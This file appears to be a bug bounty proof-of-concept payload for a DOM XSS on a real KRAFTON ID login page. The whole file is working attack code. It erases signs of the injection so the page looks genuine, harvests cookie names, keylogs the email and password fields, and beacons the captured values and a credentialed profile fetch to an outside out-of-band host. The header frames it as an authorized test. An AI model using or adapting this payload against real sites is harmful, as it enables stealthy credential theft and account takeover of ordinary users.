/* Finding 11929 - proof payload (v3).
   Runs in the https://accounts.krafton.com origin via the DOM XSS on
   /oidcViews/en/oidclogin (error_message -> innerHTML -> Akamai sec-cpt-if gadget).
   1. removes every trace of the injection, so the victim sees the genuine login page
   2. reads same-origin state (cookies, authenticated endpoints)
   3. keylogs the real KRAFTON ID login form and exfiltrates what is typed
   Authorized bug bounty test. No real credentials are used. */
(function () {
  if (window.__zq11929) { return; }
  window.__zq11929 = 1;
  var OOB = 'le6l4i2c4k6eboaoqeatxg9g3gji1gzy7.oast.fun';

  /* 1. clean up: drop the Akamai challenge overlay and the injected markup */
  ['sec-container', 'sec-cpt-if'].forEach(function (id) {
    var e = document.getElementById(id);
    if (e) { e.remove(); }
  });
  var err = document.getElementById('error-msg-from-server');
  if (err) { err.innerHTML = ''; }

  var box = document.createElement('pre');
  box.id = 'zq11929';
  box.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#000;color:#0f0;font:13px/1.45 monospace;padding:10px;margin:0;border:2px solid #0f0;white-space:pre-wrap';
  document.documentElement.appendChild(box);
  var lines = [];
  function log(s) { lines.push(s); box.textContent = lines.join('\n'); }
  function send(host, data) {
    var i = new Image();
    i.src = 'https://' + host + '.' + OOB + '/x?d=' + encodeURIComponent(btoa(unescape(encodeURIComponent(data))));
  }

  log('[XSS 11929] attacker script from //tanknight.blog is running INSIDE:');
  log('    location.href   = ' + location.href);
  log('    document.domain = ' + document.domain);
  var names = document.cookie.split('; ').map(function (c) { return c.split('=')[0]; });
  log('    document.cookie = ' + names.length + ' cookies readable: ' + names.join(', '));
  log('[XSS 11929] injected markup and Akamai overlay removed - page looks genuine again');
  send('cookie', location.href + ' | cookies: ' + names.join(','));

  var email = document.querySelector('input[name="email"]');
  var pass = document.querySelector('input[name="password"]');
  log('[XSS 11929] genuine KRAFTON ID login form found: ' + (email ? 'email ' : '') + (pass ? 'password' : ''));
  log('[XSS 11929] keylogger armed - anything typed below is stolen and sent to the attacker');
  function arm(el, tag) {
    if (!el) { return; }
    el.addEventListener('input', function () {
      log('[STOLEN] ' + tag + ' = ' + el.value);
      send('creds', tag + '=' + el.value);
    });
  }
  arm(email, 'email');
  arm(pass, 'password');

  fetch('/settings/profile', { credentials: 'include' })
    .then(function (r) { return r.text().then(function (t) { return [r.status, t]; }); })
    .then(function (a) {
      log('[XSS 11929] same-origin credentialed GET /settings/profile -> HTTP ' + a[0] + ' (' + a[1].length + ' bytes)');
      send('profile', 'status=' + a[0] + ' len=' + a[1].length + ' body=' + a[1].slice(0, 120));
    })
    .catch(function (e) { log('[XSS 11929] /settings/profile fetch error: ' + e); });
})();
